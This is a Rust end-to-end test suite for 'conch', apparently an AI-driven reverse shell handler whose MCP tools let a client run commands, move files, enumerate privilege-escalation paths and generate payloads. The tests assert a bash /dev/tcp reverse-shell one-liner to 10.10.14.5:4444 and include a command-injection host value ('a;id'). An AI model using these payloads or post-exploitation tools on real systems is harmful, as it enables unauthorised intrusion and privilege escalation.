//! End-to-end tests: spawn the real `conch` binary, a `conch listen` handler and a mock reverse
//! shell (a TCP client bridged to `/bin/sh`), then drive the CLI and the MCP stdio server exactly
//! as a user or an AI client would. Everything runs on loopback with ephemeral ports.

use std::io::{BufRead, BufReader, Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::{Child, ChildStdin, ChildStdout, Command, Output, Stdio};
use std::sync::mpsc;
use std::sync::Mutex;
use std::time::{Duration, Instant};

use serde_json::{json, Value};

fn bin() -> &'static str {
    env!("CARGO_BIN_EXE_conch")
}

fn free_port() -> u16 {
    let l = TcpListener::bind("127.0.0.1:0").expect("bind ephemeral port");
    l.local_addr().expect("local addr").port()
}

/// Two distinct free loopback ports, picked while both sockets are still bound: asking for two
/// ephemeral ports one after another can hand back the same port (the first socket is already
/// closed), which would make the listener and the control API collide on startup.
fn free_ports() -> (u16, u16) {
    let a = TcpListener::bind("127.0.0.1:0").expect("bind ephemeral port");
    let b = TcpListener::bind("127.0.0.1:0").expect("bind ephemeral port");
    let pa = a.local_addr().expect("local addr").port();
    let pb = b.local_addr().expect("local addr").port();
    (pa, pb)
}

fn unique() -> u128 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0)
}

/// Temporary directory removed on drop.
struct TempDir(PathBuf);

impl TempDir {
    fn new(tag: &str) -> Self {
        let p = std::env::temp_dir().join(format!(
            "conch-e2e-{tag}-{}-{}",
            std::process::id(),
            unique()
        ));
        std::fs::create_dir_all(&p).expect("create temp dir");
        TempDir(p)
    }
    fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

/// Child process killed and reaped on drop.
struct KillOnDrop(Child);

impl Drop for KillOnDrop {
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

fn run(ctrl: &str, args: &[&str]) -> Output {
    Command::new(bin())
        .args(args)
        .env("CONCH_CONTROL", ctrl)
        .stdin(Stdio::null())
        .output()
        .expect("run conch")
}

fn out(o: &Output) -> String {
    String::from_utf8_lossy(&o.stdout).to_string()
}

fn err(o: &Output) -> String {
    String::from_utf8_lossy(&o.stderr).to_string()
}

fn run_ok(ctrl: &str, args: &[&str]) -> String {
    let o = run(ctrl, args);
    assert!(
        o.status.success(),
        "conch {args:?} failed: status={:?} stderr={}",
        o.status.code(),
        err(&o)
    );
    out(&o)
}

/// A running `conch listen` handler on ephemeral ports plus a connected mock shell.
struct Lab {
    _dir: TempDir,
    _handler: KillOnDrop,
    _shell: KillOnDrop,
    ctrl: String,
}

impl Lab {
    fn start() -> Self {
        let dir = TempDir::new("lab");
        let (listen_port, ctrl_port) = free_ports();
        let ctrl = format!("127.0.0.1:{ctrl_port}");
        let logs = dir.path().join("logs");
        let handler = Command::new(bin())
            .args([
                "listen",
                "--listen",
                &format!("127.0.0.1:{listen_port}"),
                "--control",
                &ctrl,
                "--log-dir",
                logs.to_str().expect("utf-8 path"),
                "--no-upgrade",
            ])
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .expect("spawn conch listen");
        let handler = KillOnDrop(handler);

        // Wait until the control API answers `ls`.
        let deadline = Instant::now() + Duration::from_secs(15);
        loop {
            let o = run(&ctrl, &["ls", "--json"]);
            if o.status.success() {
                break;
            }
            assert!(
                Instant::now() < deadline,
                "control API never came up: {}",
                err(&o)
            );
            std::thread::sleep(Duration::from_millis(100));
        }

        let shell = spawn_mock_shell(listen_port);

        // Wait until the session has been probed (user/host filled in).
        let deadline = Instant::now() + Duration::from_secs(20);
        loop {
            let text = run_ok(&ctrl, &["ls", "--json"]);
            let v: Value = serde_json::from_str(&text).expect("ls --json is JSON");
            let sessions = v["sessions"].as_array().cloned().unwrap_or_default();
            if let Some(s) = sessions.first() {
                if s["user"].as_str().map(|u| !u.is_empty()).unwrap_or(false) {
                    break;
                }
            }
            assert!(
                Instant::now() < deadline,
                "session was never probed: {text}"
            );
            std::thread::sleep(Duration::from_millis(100));
        }

        Lab {
            _dir: dir,
            _handler: handler,
            _shell: shell,
            ctrl,
        }
    }
}

/// Mock reverse shell: TCP client → pipes → `/bin/sh`. No PTY (the handler runs with
/// `--no-upgrade` so the session stays a basic shell).
fn spawn_mock_shell(port: u16) -> KillOnDrop {
    let deadline = Instant::now() + Duration::from_secs(10);
    let stream = loop {
        match TcpStream::connect(("127.0.0.1", port)) {
            Ok(s) => break s,
            Err(e) => {
                assert!(Instant::now() < deadline, "mock shell connect: {e}");
                std::thread::sleep(Duration::from_millis(50));
            }
        }
    };
    let mut sh = Command::new("/bin/sh")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn /bin/sh");
    let mut sh_in = sh.stdin.take().expect("sh stdin");
    let mut sh_out = sh.stdout.take().expect("sh stdout");
    let mut sock_r = stream.try_clone().expect("clone socket");
    let mut sock_w = stream;
    std::thread::spawn(move || {
        let mut buf = [0u8; 4096];
        loop {
            match sock_r.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    if sh_in.write_all(&buf[..n]).is_err() || sh_in.flush().is_err() {
                        break;
                    }
                }
            }
        }
    });
    std::thread::spawn(move || {
        let mut buf = [0u8; 4096];
        loop {
            match sh_out.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    if sock_w.write_all(&buf[..n]).is_err() || sock_w.flush().is_err() {
                        break;
                    }
                }
            }
        }
    });
    KillOnDrop(sh)
}

#[test]
fn payloads_work_without_a_handler() {
    let o = run(
        "127.0.0.1:1",
        &["payloads", "--host", "10.10.14.5", "--port", "4444"],
    );
    assert!(o.status.success());
    let text = out(&o);
    assert!(text.contains("bash -i >& /dev/tcp/10.10.14.5/4444 0>&1"));
    assert!(text.contains("powershell"));
    assert!(text.contains("NAME") && text.contains("COMMAND"));

    let o = run(
        "127.0.0.1:1",
        &[
            "payloads",
            "--host",
            "10.10.14.5",
            "--port",
            "4444",
            "--shell",
            "python3",
        ],
    );
    assert!(o.status.success());
    let text = out(&o);
    assert_eq!(text.lines().count(), 1, "single payload expected: {text}");
    assert!(text.contains("10.10.14.5") && text.contains("4444"));

    let o = run(
        "127.0.0.1:1",
        &[
            "payloads",
            "--host",
            "10.10.14.5",
            "--port",
            "4444",
            "--os",
            "windows",
        ],
    );
    assert!(o.status.success());
    let text = out(&o);
    assert!(text.contains("powershell") && !text.contains("bash -i"));

    let o = run(
        "127.0.0.1:1",
        &[
            "payloads",
            "--host",
            "10.10.14.5",
            "--port",
            "4444",
            "--shell",
            "nope",
        ],
    );
    assert_eq!(o.status.code(), Some(1));
    assert!(err(&o).contains("unknown shell"));

    let o = run(
        "127.0.0.1:1",
        &["payloads", "--host", "a;id", "--port", "4444"],
    );
    assert_eq!(o.status.code(), Some(1));
    assert!(err(&o).contains("invalid host"));

    // version / usage exit codes
    let o = run("127.0.0.1:1", &["version"]);
    assert!(o.status.success());
    assert_eq!(
        out(&o).trim(),
        format!("conch {}", env!("CARGO_PKG_VERSION"))
    );
    let o = run("127.0.0.1:1", &["definitely-not-a-command"]);
    assert_eq!(o.status.code(), Some(2));
}

#[test]
fn cli_end_to_end_against_a_live_handler() {
    let _heavy = HEAVY.lock().unwrap_or_else(|e| e.into_inner());
    let lab = Lab::start();
    let ctrl = lab.ctrl.as_str();
    let dir = TempDir::new("files");

    // --- ls --json
    let v: Value = serde_json::from_str(&run_ok(ctrl, &["ls", "--json"])).expect("ls JSON");
    let sessions = v["sessions"].as_array().expect("sessions array");
    assert_eq!(sessions.len(), 1);
    assert_eq!(sessions[0]["id"], "s1");
    assert_eq!(sessions[0]["os"], "unix");
    assert_eq!(sessions[0]["shell"], "basic");

    // --- ls (table)
    let table = run_ok(ctrl, &["ls"]);
    assert!(table.contains("s1") && table.contains("unix"));

    // --- run
    let text = run_ok(ctrl, &["run", "s1", "echo conch-e2e-$((6*7)); id -u"]);
    assert!(text.contains("conch-e2e-42"), "run output: {text}");
    assert!(text.contains("42"), "run output: {text}");

    let v: Value = serde_json::from_str(&run_ok(ctrl, &["run", "s1", "uname -s", "--json"]))
        .expect("run JSON");
    assert_eq!(v["session"], "s1");
    assert_eq!(v["command"], "uname -s");
    assert_eq!(v["timed_out"], false);
    assert!(!v["output"].as_str().unwrap_or("").is_empty());

    // --- read
    let tail = run_ok(ctrl, &["read", "s1", "--lines", "50"]);
    assert!(tail.contains("conch-e2e-42"), "transcript tail: {tail}");

    // --- upload / download round trip
    let local = dir.path().join("upload.bin");
    let remote = dir.path().join("remote.txt");
    let back = dir.path().join("download.bin");
    let payload: Vec<u8> = b"conch upload payload\nline two with spaces\n".to_vec();
    std::fs::write(&local, &payload).expect("write local file");
    let text = run_ok(
        ctrl,
        &[
            "upload",
            "s1",
            local.to_str().unwrap(),
            remote.to_str().unwrap(),
        ],
    );
    assert!(text.contains("uploaded 42 bytes"), "upload output: {text}");
    let text = run_ok(
        ctrl,
        &[
            "download",
            "s1",
            remote.to_str().unwrap(),
            back.to_str().unwrap(),
        ],
    );
    assert!(
        text.contains("downloaded 42 bytes"),
        "download output: {text}"
    );
    assert_eq!(std::fs::read(&back).expect("read downloaded"), payload);

    // --- enum (subset, JSON to stdout and --out file)
    let enum_file = dir.path().join("enum.json");
    let text = run_ok(
        ctrl,
        &[
            "enum",
            "s1",
            "--checks",
            "identity,environment",
            "--json",
            "--out",
            enum_file.to_str().unwrap(),
        ],
    );
    let v: Value = serde_json::from_str(&text).expect("enum JSON");
    assert_eq!(v["session"], "s1");
    assert_eq!(v["os"], "unix");
    let checks = v["checks"].as_array().expect("checks array");
    assert_eq!(checks.len(), 2);
    assert_eq!(checks[0]["id"], "identity");
    assert_eq!(checks[1]["id"], "environment");
    assert!(checks.iter().all(|c| c["status"] == "ok"));
    let summary = &v["summary"];
    assert!(
        !summary["user"].as_str().unwrap_or("").is_empty(),
        "summary.user missing: {summary}"
    );
    assert!(
        !summary["uid"].as_str().unwrap_or("").is_empty(),
        "summary.uid missing: {summary}"
    );
    assert!(
        summary["path_env"].as_str().unwrap_or("").contains("/bin"),
        "PATH not parsed: {summary}"
    );
    let on_disk: Value =
        serde_json::from_str(&std::fs::read_to_string(&enum_file).expect("enum --out file"))
            .expect("enum --out is JSON");
    assert_eq!(on_disk, v);

    // --- enum with an unknown check name is a runtime error
    let o = run(ctrl, &["enum", "s1", "--checks", "nope"]);
    assert_eq!(o.status.code(), Some(1));
    assert!(err(&o).contains("unknown check"));

    // --- analyze (full enumeration) with JSON output
    let analysis_file = dir.path().join("analysis.json");
    let text = run_ok(
        ctrl,
        &[
            "analyze",
            "s1",
            "--json",
            "--out",
            analysis_file.to_str().unwrap(),
        ],
    );
    let v: Value = serde_json::from_str(&text).expect("analyze JSON");
    assert_eq!(v["session"], "s1");
    assert!(v["candidates"].is_array(), "candidates missing: {v}");
    assert!(v["kernel_hints"].is_array(), "kernel_hints missing: {v}");
    assert!(v["notes"].is_array(), "notes missing: {v}");
    for c in v["candidates"].as_array().unwrap() {
        for key in [
            "rank",
            "vector",
            "title",
            "evidence",
            "command",
            "why",
            "confidence",
            "reference",
        ] {
            assert!(c.get(key).is_some(), "candidate missing {key}: {c}");
        }
        let conf = c["confidence"].as_str().unwrap_or("");
        assert!(
            matches!(conf, "high" | "medium" | "low"),
            "bad confidence {conf}"
        );
    }
    let on_disk: Value =
        serde_json::from_str(&std::fs::read_to_string(&analysis_file).expect("analyze --out file"))
            .expect("analyze --out is JSON");
    assert_eq!(on_disk, v);

    // --- report (Markdown to stdout and --out file)
    let report_file = dir.path().join("report.md");
    let md = run_ok(
        ctrl,
        &["report", "s1", "--out", report_file.to_str().unwrap()],
    );
    for needle in [
        "# conch session report — s1",
        "## Session",
        "## Findings",
        "## Ranked privilege-escalation candidates",
        "## Kernel hints",
        "## Notes",
        "## Transcript tail",
    ] {
        assert!(md.contains(needle), "report missing {needle:?}");
    }
    assert_eq!(
        std::fs::read_to_string(&report_file).expect("report --out file"),
        md
    );

    // --- kill, then the session is gone
    let text = run_ok(ctrl, &["kill", "s1"]);
    assert!(text.contains("killed session s1"), "kill output: {text}");
    let v: Value = serde_json::from_str(&run_ok(ctrl, &["ls", "--json"])).expect("ls JSON");
    assert!(v["sessions"].as_array().unwrap().is_empty());
    let o = run(ctrl, &["run", "s1", "id"]);
    assert_eq!(o.status.code(), Some(1));
    assert!(err(&o).contains("unknown session"));
}

#[test]
fn cli_fails_cleanly_when_the_handler_is_not_running() {
    // Bind then drop to get a port that is almost certainly closed.
    let port = free_port();
    let ctrl = format!("127.0.0.1:{port}");
    let o = run(&ctrl, &["ls"]);
    assert_eq!(o.status.code(), Some(1));
    assert!(err(&o).contains("cannot connect to conch control API"));
    let o = run(&ctrl, &["run", "s1", "id"]);
    assert_eq!(o.status.code(), Some(1));
}

/// The two heavy tests each drive a full privesc enumeration; run them one at a time so a
/// 2-core CI runner is not CPU-starved into timeouts.
static HEAVY: Mutex<()> = Mutex::new(());

/// Minimal stdio MCP client for the integration test (bounded wait on every response).
struct Mcp {
    _child: KillOnDrop,
    stdin: ChildStdin,
    rx: mpsc::Receiver<String>,
    next_id: u64,
}

impl Mcp {
    fn spawn(ctrl: &str) -> Self {
        let mut child = Command::new(bin())
            .args(["mcp", "--connect", ctrl])
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .expect("spawn conch mcp");
        let stdin = child.stdin.take().expect("mcp stdin");
        let stdout: ChildStdout = child.stdout.take().expect("mcp stdout");
        let (tx, rx) = mpsc::channel();
        std::thread::spawn(move || {
            let mut reader = BufReader::new(stdout);
            let mut line = String::new();
            loop {
                line.clear();
                match reader.read_line(&mut line) {
                    Ok(0) | Err(_) => break,
                    Ok(_) => {
                        if tx.send(line.trim().to_string()).is_err() {
                            break;
                        }
                    }
                }
            }
        });
        Mcp {
            _child: KillOnDrop(child),
            stdin,
            rx,
            next_id: 0,
        }
    }

    fn send(&mut self, mut msg: Value) -> Value {
        self.next_id += 1;
        msg["jsonrpc"] = json!("2.0");
        msg["id"] = json!(self.next_id);
        let mut line = msg.to_string();
        line.push('\n');
        self.stdin.write_all(line.as_bytes()).expect("write to mcp");
        self.stdin.flush().expect("flush mcp");
        let resp = self
            .rx
            .recv_timeout(Duration::from_secs(300))
            .expect("MCP response within 300 s");
        serde_json::from_str(&resp).expect("MCP response is JSON")
    }

    fn call(&mut self, method: &str, params: Value) -> Value {
        self.send(json!({ "method": method, "params": params }))
    }

    fn tool(&mut self, name: &str, arguments: Value) -> Value {
        let resp = self.call(
            "tools/call",
            json!({ "name": name, "arguments": arguments }),
        );
        resp["result"].clone()
    }
}

#[test]
fn mcp_stdio_end_to_end_against_a_live_handler() {
    let _heavy = HEAVY.lock().unwrap_or_else(|e| e.into_inner());
    let lab = Lab::start();
    let mut mcp = Mcp::spawn(&lab.ctrl);

    // initialize
    let r = mcp.call(
        "initialize",
        json!({ "protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": { "name": "conch-e2e", "version": "1" } }),
    );
    assert_eq!(r["result"]["protocolVersion"], "2025-06-18");
    assert_eq!(r["result"]["serverInfo"]["name"], "conch");
    assert_eq!(
        r["result"]["serverInfo"]["version"],
        env!("CARGO_PKG_VERSION")
    );
    assert!(r["result"]["capabilities"]["tools"].is_object());

    // notification: no response expected
    let note =
        json!({ "jsonrpc": "2.0", "method": "notifications/initialized" }).to_string() + "\n";
    mcp.stdin.write_all(note.as_bytes()).unwrap();
    mcp.stdin.flush().unwrap();

    // ping
    assert_eq!(mcp.call("ping", json!({}))["result"], json!({}));

    // tools/list
    let r = mcp.call("tools/list", json!({}));
    let names: Vec<String> = r["result"]["tools"]
        .as_array()
        .expect("tools array")
        .iter()
        .map(|t| t["name"].as_str().unwrap_or("").to_string())
        .collect();
    assert_eq!(
        names,
        vec![
            "list_sessions",
            "get_session",
            "run_command",
            "read_output",
            "enumerate",
            "analyze_privesc",
            "get_root",
            "session_report",
            "upload_file",
            "download_file",
            "generate_payloads",
        ]
    );

    // list_sessions
    let res = mcp.tool("list_sessions", json!({}));
    assert_eq!(res["isError"], false);
    assert_eq!(res["structuredContent"]["count"], 1);
    assert_eq!(res["structuredContent"]["sessions"][0]["id"], "s1");

    // get_session
    let res = mcp.tool(
        "get_session",
        json!({ "session": "s1", "transcript_lines": 5 }),
    );
    assert_eq!(res["isError"], false);
    assert_eq!(res["structuredContent"]["session"]["id"], "s1");
    assert!(res["structuredContent"]["transcript"].is_string());

    // run_command
    let res = mcp.tool(
        "run_command",
        json!({ "session": "s1", "command": "echo mcp-e2e-works", "timeout_ms": 10000 }),
    );
    assert_eq!(res["isError"], false);
    assert!(res["structuredContent"]["output"]
        .as_str()
        .unwrap_or("")
        .contains("mcp-e2e-works"));
    assert_eq!(res["structuredContent"]["timed_out"], false);

    // read_output
    let res = mcp.tool("read_output", json!({ "session": "s1", "lines": 100 }));
    assert_eq!(res["isError"], false);
    assert!(res["content"][0]["text"]
        .as_str()
        .unwrap_or("")
        .contains("mcp-e2e-works"));

    // generate_payloads
    let res = mcp.tool(
        "generate_payloads",
        json!({ "host": "10.10.14.5", "port": 4444, "os": "unix" }),
    );
    assert_eq!(res["isError"], false);
    let payloads = res["structuredContent"]["payloads"].as_array().unwrap();
    assert!(payloads.len() >= 12);
    assert!(payloads.iter().all(|p| p["os"] == "unix"));

    // analyze_privesc: runs enumeration on first call, then serves the cached report
    let res = mcp.tool("analyze_privesc", json!({ "session": "s1" }));
    assert_eq!(res["isError"], false, "analyze_privesc: {res}");
    assert!(res["structuredContent"]["candidates"].is_array());
    assert!(res["structuredContent"]["kernel_hints"].is_array());
    assert!(res["content"][0]["text"]
        .as_str()
        .unwrap_or("")
        .contains("Privilege-escalation analysis for s1"));
    let t0 = Instant::now();
    let res = mcp.tool("analyze_privesc", json!({ "session": "s1" }));
    assert_eq!(res["isError"], false);
    assert!(
        t0.elapsed() < Duration::from_secs(5),
        "cached analyze_privesc should be fast, took {:?}",
        t0.elapsed()
    );

    // enumerate a subset (replaces the cache)
    let res = mcp.tool(
        "enumerate",
        json!({ "session": "s1", "checks": ["identity", "environment"] }),
    );
    assert_eq!(res["isError"], false);
    let checks = res["structuredContent"]["checks"].as_array().unwrap();
    assert_eq!(checks.len(), 2);
    assert!(checks.iter().all(|c| c["status"] == "ok"));

    // session_report uses the cached enumeration and returns Markdown
    let res = mcp.tool("session_report", json!({ "session": "s1" }));
    assert_eq!(res["isError"], false);
    let md = res["content"][0]["text"].as_str().unwrap_or("");
    assert!(
        md.starts_with("# conch session report — s1"),
        "report: {md:.80}"
    );
    assert!(md.contains("## Findings") && md.contains("## Transcript tail"));

    // upload_file / download_file
    let dir = TempDir::new("mcp-files");
    let local = dir.path().join("up.txt");
    let remote = dir.path().join("remote.txt");
    let back = dir.path().join("down.txt");
    let bytes = b"mcp file transfer payload\n".to_vec();
    std::fs::write(&local, &bytes).unwrap();
    let res = mcp.tool(
        "upload_file",
        json!({ "session": "s1", "local_path": local.to_str().unwrap(), "remote_path": remote.to_str().unwrap() }),
    );
    assert_eq!(res["isError"], false, "upload_file: {res}");
    assert_eq!(res["structuredContent"]["bytes"], bytes.len() as u64);
    let res = mcp.tool(
        "download_file",
        json!({ "session": "s1", "remote_path": remote.to_str().unwrap(), "local_path": back.to_str().unwrap() }),
    );
    assert_eq!(res["isError"], false, "download_file: {res}");
    assert_eq!(std::fs::read(&back).unwrap(), bytes);

    // Tool errors are results with isError=true, not protocol errors.
    let res = mcp.tool("run_command", json!({ "session": "s99", "command": "id" }));
    assert_eq!(res["isError"], true);
    assert!(res["content"][0]["text"]
        .as_str()
        .unwrap_or("")
        .contains("unknown session"));
    let res = mcp.tool(
        "generate_payloads",
        json!({ "host": "bad host", "port": 4444 }),
    );
    assert_eq!(res["isError"], true);

    // Protocol errors keep their JSON-RPC codes.
    let r = mcp.call("no/such/method", json!({}));
    assert_eq!(r["error"]["code"], -32601);
    let r = mcp.call("tools/call", json!({ "arguments": {} }));
    assert_eq!(r["error"]["code"], -32602);
}

/// Bare `conch` (no flags, no subcommand): the CONCH wordmark figlet is shown on a terminal,
/// followed by the normal help text, and the exit status stays 0. When stderr is piped the
/// banner is skipped so scripts see only plain help with no ANSI escapes.
#[test]
fn bare_conch_shows_the_wordmark_on_a_tty_and_plain_help_when_piped() {
    // Piped stderr: plain help, no banner art, no escape sequences.
    let o = Command::new(bin())
        .stdin(Stdio::null())
        .output()
        .expect("run bare conch");
    assert!(o.status.success(), "bare conch failed: {:?}", o.status);
    let e = err(&o);
    assert!(e.contains("Usage: conch"), "stderr: {e}");
    assert!(
        !e.contains("██████╗") && !e.contains('\x1b'),
        "piped help must not carry the banner: {e:?}"
    );

    // On a real pseudo-terminal the banner comes first, then the help. Drain the master until
    // the child closes the slave (read returns EIO on Linux, EOF on macOS) so slow CI runners
    // never cut the capture short.
    let py = r#"
import os, pty, re, select, subprocess, sys, time
binp = sys.argv[1]
master, slave = pty.openpty()
p = subprocess.Popen([binp], stdin=slave, stdout=slave, stderr=slave, close_fds=True)
os.close(slave)
buf = b""
deadline = time.time() + 20
while time.time() < deadline:
    r, _, _ = select.select([master], [], [], 0.5)
    if not r:
        continue
    try:
        chunk = os.read(master, 65536)
    except OSError:
        break
    if not chunk:
        break
    buf += chunk
rc = p.wait(timeout=10)
os.close(master)
raw = buf.decode(errors="replace")
# clap colorizes the help headings when TERM names a color terminal (as on CI runners),
# which splits words like "Usage: conch" with SGR escapes: strip them before matching.
text = re.sub("\x1b\\[[0-9;]*m", "", raw)
wordmark = text.find("\u2588\u2588\u2588\u2588\u2588\u2588\u2557 \u2588\u2588\u2588\u2588\u2588\u2588\u2557 \u2588\u2588\u2588\u2557   \u2588\u2588\u2557 \u2588\u2588\u2588\u2588\u2588\u2588\u2557\u2588\u2588\u2557  \u2588\u2588\u2557")
tagline = text.find("AI-native reverse shell handler")
usage = text.find("Usage: conch")
ok = wordmark != -1 and tagline > wordmark and usage > tagline
print("RC", rc)
print("WORDMARK", wordmark != -1)
print("ORDER", ok)
print("SUBCOMMANDS", "listen" in text and "root" in text and "mcp" in text)
print("COLOR", "\x1b[38;2;143;245;223m" in raw and "\x1b[38;2;61;220;132m" in raw)
if not ok:
    print("POSITIONS", wordmark, tagline, usage, len(text))
    print("TEXT", repr(raw))
"#;
    let o = Command::new("python3")
        .args(["-c", py, bin()])
        .stdin(Stdio::null())
        .output()
        .expect("run python3 pty driver");
    assert!(o.status.success(), "pty driver failed: {}", err(&o));
    let so = out(&o);
    assert!(so.contains("RC 0"), "driver output: {so}\n{}", err(&o));
    assert!(so.contains("WORDMARK True"), "driver output: {so}");
    assert!(so.contains("ORDER True"), "driver output: {so}");
    assert!(so.contains("SUBCOMMANDS True"), "driver output: {so}");
    assert!(so.contains("COLOR True"), "driver output: {so}");
}
